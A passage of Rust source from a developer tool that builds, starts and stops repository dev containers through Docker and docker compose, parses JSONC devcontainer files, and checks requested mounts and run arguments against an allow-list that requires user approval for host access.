                match s.entry(k).or_insert_with(|| json!([])) {
                    Value::Array(x) => x.push(json!(val)),
                    x => *x = json!([val]),
                }
            }
            _ => {}
        }
    }
    if plan.override_command {
        s.insert("entrypoint".into(), json!(["sh", "-c", KEEPALIVE]));
        s.insert("command".into(), Value::Null);
    }
    w.dedup();
    Ok((c, w, skipped))
}

fn push_port(s: &mut serde_json::Map<String, Value>, p: PortMap) {
    let v = json!({"mode": "ingress", "host_ip": "127.0.0.1", "target": p.container, "published": p.host.to_string(), "protocol": "tcp"});
    match s.entry("ports").or_insert_with(|| json!([])) {
        Value::Array(a) => a.push(v),
        x => *x = json!([v]),
    }
}

// running it ----------------------------------------------------------------------------------------------------------

/// The running dev container as the services see it.
#[derive(Clone, Debug, PartialEq)]
pub struct UpInfo {
    pub container_id: String,
    pub remote_user: String,
    pub remote_workspace_folder: String,
    pub remote_env: BTreeMap<String, Option<String>>,
    pub compose: bool,
}

fn ups() -> &'static Mutex<HashMap<String, UpInfo>> {
    static U: OnceLock<Mutex<HashMap<String, UpInfo>>> = OnceLock::new();
    U.get_or_init(Default::default)
}

fn up_key(e: &Engine, p: &Project) -> String {
    format!("{}|{}", e.data.display(), p.id)
}

fn lifecycle_key(project: &str) -> String {
    format!("devcontainer.lifecycle:{project}")
}

fn compose_file(e: &Engine, p: &Project) -> PathBuf {
    work_dir(e).join(&p.id).join("compose.json")
}

/// The grant key for a project's devcontainer file (`approvals::granted(e, key, hash)`).
pub fn grant_key(project: &str) -> String {
    format!("devcontainer:{project}")
}

/// Ports the project's services use: published on 127.0.0.1 from the dev container.
fn service_ports(e: &Engine, p: &Project) -> Vec<u16> {
    let mut v: Vec<u16> = e.store.services(Some(&p.id)).iter().filter_map(|s| s.port).collect();
    v.sort_unstable();
    v.dedup();
    v
}

fn sha(parts: &[&str]) -> String {
    let mut h = ring::digest::Context::new(&ring::digest::SHA256);
    for p in parts {
        h.update(p.as_bytes());
        h.update(b"\0");
    }
    crate::vault::hex(h.finish().as_ref())
}

/// The environment of Forge's own docker processes: `BASE_ENV` as the engine has it (compose reads variables from
/// it), never the rest of the person's login environment.
fn base_env_vars() -> Vec<(String, std::ffi::OsString)> {
    std::env::vars_os().filter_map(|(k, v)| k.to_str().filter(|k| base_env(k)).map(|k| (k.to_string(), v))).collect()
}

fn docker(bin: &str, args: &[&str], timeout: Duration) -> Result<String, String> {
    let (code, out) = run_capture(Command::new(bin).args(args), timeout)?;
    if code != 0 {
        return Err(out.trim().lines().last().unwrap_or("docker failed").to_string());
    }
    Ok(out)
}

fn log_tail(e: &Engine, p: &Project, log_as: &str, out: &str, failed: bool) {
    for l in out.lines().rev().take(30).collect::<Vec<_>>().into_iter().rev() {
        e.logs.push(&p.id, log_as, &format!("[devcontainer] {l}"), failed);
    }
}

/// A devcontainer file read and judged, ready to run (or to ask about).
pub struct Prepared {
    pub rel: &'static str,
    pub hash: String,
    pub plan: Plan,
    /// The compose config Forge runs (compose devcontainers).
    pub compose: Option<Value>,
}

/// Reads the repo's devcontainer file and plans it. A file that asks for more than a plain container (host commands,
/// privileges, host mounts, the computer's environment) runs only when the person allowed this exact file: otherwise
/// Forge asks (an approval card, here only) and says so in the error. `bin` renders a compose file.
pub fn prepare(e: &Engine, p: &Project, bin: &str) -> Result<Prepared, String> {
    let root = Path::new(&p.path);
    let rel = repo_devcontainer(root).ok_or_else(|| format!("{} runs in a dev container but has no devcontainer.json: add one, or run it on this computer", p.name))?;
    let text = std::fs::read_to_string(root.join(rel)).map_err(|x| x.to_string())?;
    let cfg = parse_jsonc(&text).map_err(|x| format!("{rel} isn't valid JSON: {x}"))?;
    let cx = Cx::new(root, &root.join(rel).parent().map(Path::to_path_buf).unwrap_or_else(|| root.to_path_buf()), &e.data);
    let hash = grant_hash(&cx, &text, &cfg);
    // Planned as if allowed: nothing of it runs before the check below.
    let env = |n: &str| std::env::var(n).ok();
    let plan = plan(&cfg, &service_ports(e, p), &cx, true, &env).map_err(|x| format!("{}'s {rel}: {x}", p.name))?;
    let mut wants = plan.wants.clone();
    let mut skipped = plan.skipped.clone();
    let mut compose = None;
    if let Source::Compose { files, .. } = &plan.source {
        let rendered = compose_config(bin, &dc_name(&p.id), files)?;
        let (v, w, s) = vet_compose(&rendered, &plan, &p.id, &cx, true).map_err(|x| format!("{}'s {rel}: {x}", p.name))?;
        wants.extend(w);
        skipped.extend(s);
        compose = Some(v);
    }
    if !wants.is_empty() && !crate::approvals::granted(e, &grant_key(&p.id), &hash) {
        let mut spec = crate::approvals::Spec::new("devcontainer", &format!("run {}'s dev container with extra access", p.name));
        spec.lines = std::iter::once(format!("{rel} asks for:")).chain(wants.iter().map(|w| format!("- {w}"))).chain(std::iter::once("An edit to this file, its Dockerfile, its compose files or the script it runs asks again. The other files of the build folder are not covered.".to_string())).collect();
        spec.project = Some(p.id.clone());
        spec.target = hash.clone();
        spec.here_only = true;
        spec.grant = vec![crate::approvals::Grant::new(&grant_key(&p.id), &hash)];
        let a = crate::approvals::ask(e, spec).map_err(|m| format!("{}'s {rel} asks for more than a plain container. {m}", p.name))?;
        return Err(format!("{}'s {rel} asks for more than a plain container ({}). Forge asked in the window (approval {}): allow it there, then start again.", p.name, wants.join("; "), a.id));
    }
    Ok(Prepared { rel, hash, plan: Plan { skipped, wants, ..plan }, compose })
}

/// `docker compose config`: the compose files as docker reads them (merged, paths absolute, variables filled from
/// Forge's short environment only).
fn compose_config(bin: &str, name: &str, files: &[PathBuf]) -> Result<Value, String> {
    let mut c = Command::new(bin);
    c.args(["compose", "-p", name]);
    for f in files {
        c.arg("-f").arg(f);
    }
    c.args(["config", "--format", "json"]).env_clear().envs(base_env_vars());
    if let Some(d) = files.first().and_then(|f| f.parent()) {
        c.current_dir(d);
    }
    let (code, out) = run_capture(&mut c, Duration::from_secs(300))?;
    if code != 0 {
        return Err(format!("docker compose config: {}", out.trim().lines().last().unwrap_or("failed")));
    }
    // stdout (one JSON document) comes first; warnings after it are not part of it.
    serde_json::Deserializer::from_str(&out).into_iter::<Value>().next().and_then(Result::ok).ok_or_else(|| "docker compose config printed no config".to_string())
}

/// The image (pulled by `docker run`, or built and tagged by the config and Dockerfile's hash) and the container,
/// made again only when its plan changed. Its id.
fn image_up(e: &Engine, p: &Project, log_as: &str, bin: &str, prep: &Prepared) -> Result<String, String> {
    let plan = &prep.plan;
    let name = dc_name(&p.id);
    let image = match &plan.source {
        Source::Image(i) => i.clone(),
        Source::Build { .. } => {
            let tag = format!("{name}:{}", &sha(&[&prep.hash, &build_args(&plan.source, "").join("\0")])[..12]);
            if docker(bin, &["image", "inspect", &tag], Duration::from_secs(30)).is_err() {
                e.logs.push(&p.id, log_as, &format!("[forge] building the dev container image {tag}"), false);
                let (code, out) = run_capture(Command::new(bin).args(build_args(&plan.source, &tag)).current_dir(&p.path), Duration::from_secs(60 * 60))?;
                log_tail(e, p, log_as, &out, code != 0);
                if code != 0 {
                    return Err(format!("docker build: {}", out.trim().lines().last().unwrap_or("failed")));
                }
            }
            tag
        }
        Source::Compose { .. } => return Err("a compose devcontainer runs through docker compose".into()),
    };
    let env_text = env_file_text(&plan.container_env)?;
    let config = sha(&[&run_args(plan, &p.id, &image, "", None).join("\0"), &env_text])[..16].to_string();
    let state = docker(bin, &["container", "inspect", "-f", "{{.State.Running}} {{index .Config.Labels \"forge.devcontainer\"}}", &name], Duration::from_secs(15)).map(|s| s.trim().to_string());
    match state {
        Ok(s) if s == format!("true {config}") => {}
        Ok(s) if s == format!("false {config}") => {
            docker(bin, &["start", &name], Duration::from_secs(120)).map_err(|x| format!("docker start: {x}"))?;
        }
        other => {
            if other.is_ok() {
                let _ = docker(bin, &["rm", "-f", &name], Duration::from_secs(60));
            }
            e.logs.push(&p.id, log_as, &format!("[forge] dev container {name} from {image} (the first start pulls the image)"), false);
            let file = (!plan.container_env.is_empty()).then(|| work_dir(e).join("tmp").join(format!("ctr-{}.env", super::rand_hex(8))));
            if let Some(f) = &file {
                std::fs::create_dir_all(f.parent().unwrap()).map_err(|x| x.to_string())?;
                crate::vault::write_private(f, env_text.as_bytes())?;
            }
            let res = run_capture(Command::new(bin).args(run_args(plan, &p.id, &image, &config, file.as_deref())), Duration::from_secs(20 * 60));
            if let Some(f) = &file {
                let _ = std::fs::remove_file(f);
            }
            let (code, out) = res?;
            if code != 0 {
                log_tail(e, p, log_as, &out, true);
                return Err(format!("docker run: {}", out.trim().lines().last().unwrap_or("failed")));
            }
        }
    }
    docker(bin, &["container", "inspect", "-f", "{{.Id}}", &name], Duration::from_secs(15)).map(|s| s.trim().to_string())
}

/// `docker compose up -d` with the judged config Forge wrote; the main service's container id.
fn compose_up(e: &Engine, p: &Project, log_as: &str, bin: &str, prep: &Prepared, cfg: &Value) -> Result<String, String> {
    let Source::Compose { service, run_services, .. } = &prep.plan.source else { return Err("not a compose devcontainer".into()) };
    let name = dc_name(&p.id);
    let file = compose_file(e, p);
    std::fs::create_dir_all(file.parent().unwrap()).map_err(|x| x.to_string())?;
    crate::vault::write_private(&file, serde_json::to_string_pretty(cfg).unwrap_or_default().as_bytes())?;
    e.logs.push(&p.id, log_as, &format!("[forge] docker compose up ({name}; the first start pulls or builds the images)"), false);
    let mut c = Command::new(bin);
    c.args(["compose", "-p", &name, "-f"]).arg(&file).args(["up", "-d"]);
    if !run_services.is_empty() {
        c.arg(service).args(run_services);
    }
    c.env_clear().envs(base_env_vars()).current_dir(file.parent().unwrap());
    let (code, out) = run_capture(&mut c, Duration::from_secs(60 * 60))?;
    log_tail(e, p, log_as, &out, code != 0);
    if code != 0 {
        return Err(format!("docker compose up: {}", out.trim().lines().last().unwrap_or("failed")));
    }
    let ids = docker(bin, &["ps", "-q", "--no-trunc", "--filter", &format!("label=com.docker.compose.project={name}"), "--filter", &format!("label=com.docker.compose.service={service}")], Duration::from_secs(15))?;
    ids.lines().next().map(|s| s.trim().to_string()).filter(|s| !s.is_empty()).ok_or_else(|| format!("docker compose up: service {service} is not running"))
}

/// One lifecycle command (`cmd`: its key and script) in the container, its output in the service's log.
fn exec_lifecycle(e: &Engine, p: &Project, log_as: &str, bin: &str, plan: &Plan, id: &str, cmd: (&str, &str)) -> Result<(), String> {
    let (key, script) = cmd;
    e.logs.push(&p.id, log_as, &format!("[forge] {key}"), false);
    let mut c = Command::new(bin);
    c.args(exec_args(plan, id)).env(DC_CMD, format!("{}{script}", env_script(&plan.remote_env)));
    let (code, out) = run_capture(&mut c, Duration::from_secs(30 * 60))?;
    log_tail(e, p, log_as, &out, code != 0);
    if code != 0 {
        return Err(format!("{key} failed (exit {code}): {}", out.trim().lines().last().unwrap_or("no output")));
    }
    Ok(())
}

/// onCreate / updateContent / postCreate once per container, postStart once per start of it.
fn lifecycle(e: &Engine, p: &Project, log_as: &str, bin: &str, plan: &Plan, id: &str) -> Result<(), String> {
    let st = docker(bin, &["container", "inspect", "-f", "{{.Id}} {{.State.StartedAt}}", id], Duration::from_secs(15))?;
    let (full, started) = st.trim().split_once(' ').ok_or("docker inspect: no start time")?;
    let key = lifecycle_key(&p.id);
    let mut rec = e.store.setting(&key).unwrap_or_else(|| json!({}));
    if rec["id"].as_str() != Some(full) {
        for (k, script) in &plan.create {
            exec_lifecycle(e, p, log_as, bin, plan, full, (k, script))?;
        }
        rec = json!({"id": full, "started": ""});
        e.store.set_setting(&key, &rec)?;
    }
    if rec["started"].as_str() != Some(started) {
        if let Some(script) = &plan.post_start {
            exec_lifecycle(e, p, log_as, bin, plan, full, ("postStartCommand", script))?;
        }
        e.store.set_setting(&key, &json!({"id": full, "started": started}))?;
    }
    Ok(())
}

/// Brings the dev container up (builds it the first time, reuses a running one) and keeps what services need.
pub fn up(e: &Engine, p: &Project, log_as: &str) -> Result<UpInfo, String> {
    // One at a time: services starting together share one container.
    static LOCK: Mutex<()> = Mutex::new(());
    let _one = LOCK.lock().unwrap_or_else(|x| x.into_inner());
    let bin = containers::engine().ok_or("The dev container needs Docker: install it, or run it on this computer")?;
    let key = up_key(e, p);
    if let Some(i) = ups().lock().unwrap().get(&key).cloned()
        && docker(&bin, &["container", "inspect", "-f", "{{.State.Running}}", &i.container_id], Duration::from_secs(15)).is_ok_and(|o| o.trim() == "true")
    {
        return Ok(i);
    }
    let prep = prepare(e, p, &bin)?;
    if !prep.plan.skipped.is_empty() {
        e.logs.push(&p.id, log_as, &format!("[forge] {} skipped: {}", prep.rel, prep.plan.skipped.join("; ")), false);
    }
    for argv in &prep.plan.initialize {
        e.logs.push(&p.id, log_as, "[forge] initializeCommand (on this computer)", false);
        let mut c = Command::new(&argv[0]);
        c.args(&argv[1..]).env_clear().envs(base_env_vars()).current_dir(&p.path);
        let (code, out) = run_capture(&mut c, Duration::from_secs(30 * 60))?;
        log_tail(e, p, log_as, &out, code != 0);
        if code != 0 {
            return Err(format!("initializeCommand failed (exit {code}): {}", out.trim().lines().last().unwrap_or("no output")));
        }
    }
    let id = match &prep.compose {
        Some(cfg) => compose_up(e, p, log_as, &bin, &prep, cfg)?,
        None => image_up(e, p, log_as, &bin, &prep)?,
    };
    lifecycle(e, p, log_as, &bin, &prep.plan, &id)?;
    let info = UpInfo { container_id: id, remote_user: prep.plan.remote_user.clone(), remote_workspace_folder: prep.plan.workspace_folder.clone(), remote_env: prep.plan.remote_env.clone(), compose: prep.compose.is_some() };
    ups().lock().unwrap().insert(key, info.clone());
    Ok(info)
}

/// A service in the dev container: `docker exec` with its env by name, `remoteEnv` and the command in `FORGE_DC_CMD`.
pub fn wrap(e: &Engine, p: &Project, s: &Service, mut spec: Spec) -> Result<Spec, String> {
    let bin = containers::engine().ok_or("This service runs in the dev container and Docker is not installed: install it, or run it on this computer (Runner tab)")?;
    let info = up(e, p, &s.name)?;
    let names = forwardable(spec.env.keys().cloned().chain(spec.port.map(|_| "PORT".to_string())));
    // The container is on a bridge network: the host's localhost is `host.docker.internal` from inside.
    for v in spec.env.values_mut() {
        *v = to_container_host(v);
    }
    // The service's own env (vault, links) wins over the file's `remoteEnv`.
    let remote: BTreeMap<String, Option<String>> = info.remote_env.iter().filter(|(k, _)| !names.contains(k)).map(|(k, v)| (k.clone(), v.clone())).collect();
    spec.env.insert(DC_CMD.into(), dc_inner(&s.name, &s.cwd, &s.command, &env_script(&remote)));
    // The supervisor sets PORT for the docker client; `-e PORT` passes it on.
    Ok(Spec { cmd: dc_exec_line(&engine_name(&bin), &info, &s.name, &names, cfg!(windows)), cwd: PathBuf::from(&p.path), ..spec })
}

/// After a dev container service stopped: what it left inside is killed (`docker exec` being killed doesn't stop it),
/// and with the project's last one the container stops too (the next start runs postStartCommand again).
pub fn on_stop(e: &Engine, p: &Project, s: &Service) {
    let key = up_key(e, p);
    let Some(i) = ups().lock().unwrap().get(&key).cloned() else { return };
    let Some(bin) = containers::engine() else { return };
    let _ = docker(&bin, &["exec", &i.container_id, "sh", "-c", &kill_marked(&s.name)], Duration::from_secs(30));
    let others = e.store.services(Some(&p.id)).into_iter().any(|x| {
        x.name != s.name && runner_of(e, &x.id) == "devcontainer" && e.sup.status(&p.id, &x.name).is_some_and(|st| matches!(st.state, crate::supervisor::State::Running | crate::supervisor::State::Starting))
    });
    if others {
        return;
    }
    ups().lock().unwrap().remove(&key);
    if i.compose {
        let mut c = Command::new(&bin);
        c.args(["compose", "-p", &dc_name(&p.id), "-f"]).arg(compose_file(e, p)).arg("stop").env_clear().envs(base_env_vars());
        let _ = run_capture(&mut c, Duration::from_secs(120));
    } else {
        let _ = docker(&bin, &["stop", "-t", "10", &dc_name(&p.id)], Duration::from_secs(30));
    }
}

/// The project is going: its dev container, compose project (named volumes stay) and built images go with it.
pub fn remove(e: &Engine, p: &Project) {
    ups().lock().unwrap().remove(&up_key(e, p));
    let _ = e.store.delete_setting(&lifecycle_key(&p.id));
    let Some(bin) = containers::engine() else { return };
    let name = dc_name(&p.id);
    let file = compose_file(e, p);
    if file.is_file() {
        let mut c = Command::new(&bin);
        c.args(["compose", "-p", &name, "-f"]).arg(&file).args(["down", "--remove-orphans"]).env_clear().envs(base_env_vars());
        let _ = run_capture(&mut c, Duration::from_secs(300));
    }
    let _ = docker(&bin, &["rm", "-f", &name], Duration::from_secs(60));
    if let Ok(ids) = docker(&bin, &["image", "ls", "-q", "--filter", &format!("reference={name}")], Duration::from_secs(30)) {
        for id in ids.lines().map(str::trim).filter(|x| !x.is_empty()) {
            let _ = docker(&bin, &["rmi", "-f", id], Duration::from_secs(60));
        }
    }
    let _ = std::fs::remove_dir_all(work_dir(e).join(&p.id));
}

/// What the Runner tab shows about the repo's devcontainer file.
pub fn state(e: &Engine, p: &Project) -> Value {
    let root = Path::new(&p.path);
    let existing = repo_devcontainer(root);
    let text = existing.and_then(|rel| std::fs::read_to_string(root.join(rel)).ok());
    let cx = existing.map(|rel| Cx::new(root, &root.join(rel).parent().map(Path::to_path_buf).unwrap_or_else(|| root.to_path_buf()), &e.data));
    let parsed = text.as_deref().map(parse_jsonc);
    let planned = match (&parsed, &cx) {
        (Some(Ok(v)), Some(cx)) => Some(plan(v, &[], cx, true, &|_| None)),
        _ => None,
    };
    let problem = existing.and_then(|rel| match (&parsed, &planned) {
        (_, Some(Ok(_))) => None,
        (_, Some(Err(x))) => Some(x.clone()),
        (Some(Err(x)), _) => Some(format!("{rel} isn't valid JSON: {x}")),
        _ => Some(format!("{rel} isn't valid JSON: unreadable")),
    });
    let (wants, skipped) = match &planned {
        Some(Ok(pl)) => (pl.wants.clone(), pl.skipped.clone()),
        _ => (vec![], vec![]),
    };
    let allowed = match (&parsed, &cx, &text) {
        (Some(Ok(v)), Some(cx), Some(t)) => crate::approvals::granted(e, &grant_key(&p.id), &grant_hash(cx, t, v)),
        _ => false,
    };
    json!({"file": existing, "problem": problem, "wants": wants, "skipped": skipped, "allowed": allowed, "container": dc_name(&p.id)})
}

// the devcontainer file -----------------------------------------------------------------------------------------------

/// The repo's devcontainer.json (relative), or None.
pub fn repo_devcontainer(path: &Path) -> Option<&'static str> {
    DEVCONTAINER_FILES.iter().copied().find(|f| path.join(f).is_file())
}

/// JSON with comments and trailing commas (devcontainer.json is JSONC).
pub fn parse_jsonc(text: &str) -> Result<Value, String> {
    // Strings are copied whole in both passes, so `//` or `,}` inside one is left alone.
    fn copy_string(b: &[char], i: &mut usize, out: &mut String) {
        out.push('"');
        *i += 1;
        while *i < b.len() && b[*i] != '"' {
            if b[*i] == '\\' && *i + 1 < b.len() {
                out.push(b[*i]);
                *i += 1;
            }
            out.push(b[*i]);
            *i += 1;
        }
        if *i < b.len() {
            out.push('"');
        }
        *i += 1;
    }
    let b: Vec<char> = text.chars().collect();
    let mut plain = String::with_capacity(text.len());
    let mut i = 0;
    while i < b.len() {
        if b[i] == '"' {
            copy_string(&b, &mut i, &mut plain);
        } else if b[i] == '/' && b.get(i + 1) == Some(&'/') {
            while i < b.len() && b[i] != '\n' {
                i += 1;
            }
        } else if b[i] == '/' && b.get(i + 1) == Some(&'*') {
            i += 2;
            while i < b.len() && !(b[i] == '*' && b.get(i + 1) == Some(&'/')) {
                i += 1;
            }
            i += 2;
        } else {
            plain.push(b[i]);
            i += 1;
        }
    }
    let b: Vec<char> = plain.chars().collect();
    let mut out = String::with_capacity(plain.len());
    let mut i = 0;
    while i < b.len() {
        if b[i] == '"' {
            copy_string(&b, &mut i, &mut out);
            continue;
        }
        if b[i] == ',' {
            let next = b[i + 1..].iter().find(|c| !c.is_whitespace());
            if matches!(next, Some('}') | Some(']')) {
                i += 1;
                continue;
            }
        }
        out.push(b[i]);
        i += 1;
    }
    serde_json::from_str(&out).map_err(|e| e.to_string())
}

// The devcontainer allow-list ---------------------------------------------------------------------------------------
//
// Nothing a repo's devcontainer file asks for runs unless it is on Forge's short list of harmless things or the person
// allowed this exact file (the hash covers the JSON and the files it points at). One pass, `compose`, builds both what
// runs (`allowed` or not) and what the card lists, so the two cannot drift apart.

/// Where a devcontainer file lives and what Forge keeps out of it.
pub struct Cx {
    /// The repo as the project names it.
    pub repo: PathBuf,
    repo_real: PathBuf,
    /// The folder of devcontainer.json (build paths are relative to it).
    pub base: PathBuf,
    data_raw: PathBuf,
    data_real: PathBuf,
}

impl Cx {
    pub fn new(repo: &Path, base: &Path, data: &Path) -> Cx {
        Cx {
            repo: repo.to_path_buf(),
            repo_real: resolve(repo).unwrap_or_else(|| repo.to_path_buf()),
            base: base.to_path_buf(),
            data_raw: data.to_path_buf(),
            data_real: resolve(data).unwrap_or_else(|| data.to_path_buf()),
        }
    }
    fn inside_repo(&self, p: &Path) -> bool {
        p.starts_with(&self.repo_real)
    }
    /// Forge's data folder is never mounted: not itself, not a folder inside it, not a folder that contains it.
    fn touches_data(&self, p: &Path) -> bool {
        p.starts_with(&self.data_real) || self.data_real.starts_with(p) || p.starts_with(&self.data_raw) || self.data_raw.starts_with(p)
    }
    fn names_data(&self, t: &str) -> bool {
        t.contains(self.data_real.to_string_lossy().as_ref()) || t.contains(self.data_raw.to_string_lossy().as_ref())
    }
}

/// An absolute path with every symlink resolved, also when its last parts don't exist yet. None: relative, a `..` in
/// a part that doesn't exist, or a dangling link (where it ends up can't be known).
fn resolve(p: &Path) -> Option<PathBuf> {
    if !p.is_absolute() {
        return None;
    }
    let mut tail: Vec<std::ffi::OsString> = vec![];
    let mut cur = p.to_path_buf();
    loop {
        if let Ok(c) = cur.canonicalize() {
            let mut out = c;
            for t in tail.iter().rev() {
                out.push(t);
            }
            return Some(out);
        }
        if cur.symlink_metadata().is_ok() {
            return None;
        }
        tail.push(cur.file_name()?.to_os_string());
        cur = cur.parent()?.to_path_buf();
    }
}

/// One mount with its keys lower-cased and its fields apart: what Forge judges, and rebuilds the argument from.
#[derive(Default, Debug)]
struct Mnt {
    ty: String,
    src: String,
    dst: String,
    ro: bool,
    extra: Vec<(String, String)>,
}

fn clean(s: &str) -> bool {
    !s.contains([',', '"', '\n', '\r', '\0'])
}

fn volume_name(s: &str) -> bool {
    !s.is_empty() && s.len() < 128 && s.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '.' | '-'))
}

fn mnt_from_kv(kv: Vec<(String, String)>) -> Option<Mnt> {
    let mut m = Mnt { ty: "bind".into(), ..Default::default() };
    let (mut t, mut s, mut d) = (false, false, false);
    for (k, v) in kv {
        let k = k.trim().to_lowercase();
        let v = v.trim().to_string();
        let once = |seen: &mut bool| !std::mem::replace(seen, true);
        match k.as_str() {
            "type" if once(&mut t) => m.ty = v.to_lowercase(),
            "source" | "src" if once(&mut s) => m.src = v,
            "target" | "destination" | "dst" if once(&mut d) => m.dst = v,
            "type" | "source" | "src" | "target" | "destination" | "dst" => return None,
            "readonly" | "ro" => m.ro = v.is_empty() || matches!(v.to_lowercase().as_str(), "true" | "1" | "t"),
            // A named volume bound to a host folder (`volume-opt=device=/`): never.
            "volume-opt" => return None,
            // Docker Desktop's old hint: nothing on Linux, nothing to judge.
            "consistency" => {}
            _ => m.extra.push((k, v)),
        }
    }
    Some(m)
}

/// `type=bind,source=/a,target=/b` (keys in any case).
fn mnt_from_text(t: &str) -> Option<Mnt> {
    mnt_from_kv(t.split(',').map(str::trim).filter(|p| !p.is_empty()).map(|p| p.split_once('=').map(|(k, v)| (k.to_string(), v.to_string())).unwrap_or((p.to_string(), String::new()))).collect())
}

/// The `-v` / `--volume` form: `src:dst[:opts]`, or one path (an anonymous volume).
fn mnt_from_volume(v: &str) -> Option<Mnt> {
    let mut parts: Vec<String> = v.split(':').map(String::from).collect();
    if parts.len() >= 3 && parts[0].len() == 1 && parts[0].chars().all(|c| c.is_ascii_alphabetic()) && (parts[1].starts_with('\\') || parts[1].starts_with('/')) {
        let second = parts.remove(1);
        parts[0] = format!("{}:{second}", parts[0]);
    }
    let (src, dst, opts) = match parts.len() {
        1 => (String::new(), parts[0].clone(), String::new()),
        2 => (parts[0].clone(), parts[1].clone(), String::new()),
        3 => (parts[0].clone(), parts[1].clone(), parts[2].clone()),
        _ => return None,
    };
    let mut m = Mnt { dst, ..Default::default() };
    for o in opts.split(',').filter(|o| !o.is_empty()) {
        match o {
            "ro" => m.ro = true,
            "rw" | "z" | "Z" => {}
            _ => return None,
        }
    }
    let pathy = src.contains(['/', '\\']) || src.starts_with(['~', '.']) || src.starts_with("${");
    m.ty = if src.is_empty() || !pathy { "volume".into() } else { "bind".into() };
    m.src = src;
    Some(m)
}

fn mnt_of(v: &Value) -> Option<Mnt> {
    match v {
        Value::Object(o) => mnt_from_kv(o.iter().map(|(k, x)| (k.clone(), x.as_str().map(String::from).unwrap_or_else(|| x.to_string()))).collect()),
        Value::String(t) if t.contains('=') => mnt_from_text(t),
        Value::String(t) => mnt_from_volume(t),
        _ => None,
    }
}

/// Judges a mount and rebuilds it. None: it never runs (Forge's data folder or a folder holding it, a comma or quote
/// in a field, a volume option, an unresolvable path). Some((argument, Some(why))): runs only once the person allowed
/// this file.
fn mount_of(m: Option<Mnt>, cx: &Cx) -> Option<(String, Option<String>)> {
    let mut m = m?;
    if ![&m.ty, &m.src, &m.dst].iter().all(|s| clean(s)) || m.extra.iter().any(|(k, v)| !clean(k) || !clean(v)) || m.dst.is_empty() {
        return None;
    }
    let mut why: Option<String> = None;
    match m.ty.as_str() {
        "tmpfs" if m.src.is_empty() => {}
        "volume" if m.src.is_empty() || volume_name(&m.src) => {}
        "bind" => {
            let raw = m.src.replacen("${localWorkspaceFolder}", &cx.repo.to_string_lossy(), 1);
            if raw.is_empty() || raw.contains("${") {
                return None;
            }
            if raw.starts_with('/') {
                let real = resolve(Path::new(&raw))?;
                if cx.touches_data(&real) {
                    return None;
                }
                m.src = real.to_string_lossy().into_owned();
                if !cx.inside_repo(&real) {
                    why = Some(format!("mounts a folder of this computer: {}", m.src));
                }
            } else {
                m.src = raw.clone();
                why = Some(format!("mounts a folder of this computer: {raw}"));
            }
        }
        "tmpfs" | "volume" => return None,
        other => why = Some(format!("mounts of type {other}")),
    }
    if why.is_none() && !m.extra.is_empty() {
        why = Some(format!("mount options: {}", m.extra.iter().map(|(k, _)| k.as_str()).collect::<Vec<_>>().join(", ")));
    }
    let mut s = format!("type={}", m.ty);
    if !m.src.is_empty() {
        s.push_str(&format!(",source={}", m.src));
    }
    s.push_str(&format!(",target={}", m.dst));
    if m.ro {
        s.push_str(",readonly");
    }
    for (k, v) in &m.extra {
        s.push_str(&if v.is_empty() { format!(",{k}") } else { format!(",{k}={v}") });
    }
    Some((s, why))
}

/// A build path (`context`, `dockerfile`), relative to the devcontainer file's folder: Some(why) when it leaves the
/// project; Err when it reaches Forge's data folder or can't be resolved.
fn build_path(v: &Value, cx: &Cx) -> Result<Option<String>, ()> {
    let Some(s) = v.as_str() else { return Ok(None) };
    if s.contains("${") {
        return Err(());
    }
    let real = resolve(&cx.base.join(s)).ok_or(())?;
    if cx.touches_data(&real) {
        return Err(());
    }
    Ok((!cx.inside_repo(&real)).then(|| format!("builds with a file or folder outside this project: {}", real.display())))
}

fn run_args_of(o: &serde_json::Map<String, Value>) -> Vec<String> {
    o.get("runArgs").and_then(|v| v.as_array()).map(|a| a.iter().map(|x| x.as_str().map(String::from).unwrap_or_else(|| x.to_string())).collect()).unwrap_or_default()
}

/// The value of a flag: attached (`--x=v`, `-xv`), or the next entry.
fn value_of(args: &[String], i: &mut usize, attached: Option<String>) -> String {
    match attached {
        Some(v) => {
            *i += 1;
            v
        }
        None => {
            let v = args.get(*i + 1).cloned().unwrap_or_default();
            *i += 2;
            v
        }
    }
}

/// One `runArgs` entry split: (flag, attached value). A short flag is `-` plus one letter, with leading boolean
/// letters (`-itv`) allowed only before `v`, `p` or `P`. None: a form Forge doesn't parse.
fn split_flag(a: &str) -> Option<(String, Option<String>)> {
    if let Some(rest) = a.strip_prefix("--") {
        return (!rest.is_empty()).then(|| match rest.split_once('=') {
            Some((f, v)) => (format!("--{f}"), Some(v.to_string())),
            None => (a.to_string(), None),
        });
    }
    let chars: Vec<char> = a.strip_prefix('-')?.chars().collect();
    let pos = chars.iter().position(|c| !"itdq".contains(*c))?;
    let ch = chars[pos];
    if pos > 0 && !matches!(ch, 'v' | 'p' | 'P') {
        return None;
    }
    let rest: String = chars[pos + 1..].iter().collect();
    let rest = rest.strip_prefix('=').map(String::from).unwrap_or(rest);
    Some((format!("-{ch}"), (!rest.is_empty()).then_some(rest)))
}

/// `runArgs`: only the known-harmless flags, in one normal form (`--flag=value`); mounts judged like `mounts`; Forge's
/// own networking dropped; everything else listed for the card and kept only for an allowed file.
fn compose_run_args(o: &serde_json::Map<String, Value>, cx: &Cx, allowed: bool, w: &mut Vec<String>) -> Vec<String> {
    let args = run_args_of(o);
    let mut kept: Vec<String> = vec![];
    let mut i = 0;
    while i < args.len() {
        let start = i;
        let Some((flag, attached)) = split_flag(&args[i]) else {
            // A form Forge doesn't parse (`-itx`, a bare word): never run silently.
            w.push(format!("runArgs {}", args[i]));
            if allowed && !cx.names_data(&args[i]) {
                kept.push(args[i].clone());
            }
            i += 1;
            continue;
        };
        let has_value = attached.is_some();
        match flag.as_str() {
            "--network" | "--net" | "-p" | "--publish" | "--add-host" => {
                value_of(&args, &mut i, attached);
            }
            "--publish-all" | "-P" => i += 1,
            "--volume" | "-v" | "--mount" => {
                let v = value_of(&args, &mut i, attached);
                let m = if flag == "--mount" { mnt_from_text(&v) } else { mnt_from_volume(&v) };
                if let Some((s, why)) = mount_of(m, cx) {
                    if let Some(why) = &why {
                        w.push(format!("a runArgs mount: {why}"));
                    }
                    if allowed || why.is_none() {
                        kept.push(format!("--mount={s}"));
                    }
                }
            }
            "--label" | "-l" | "--name" | "--env" | "-e" | "--user" | "-u" | "--memory" | "-m" | "--cpus" | "--hostname" | "-h" | "--shm-size" => {
                let long = match flag.as_str() {
                    "-l" => "--label",
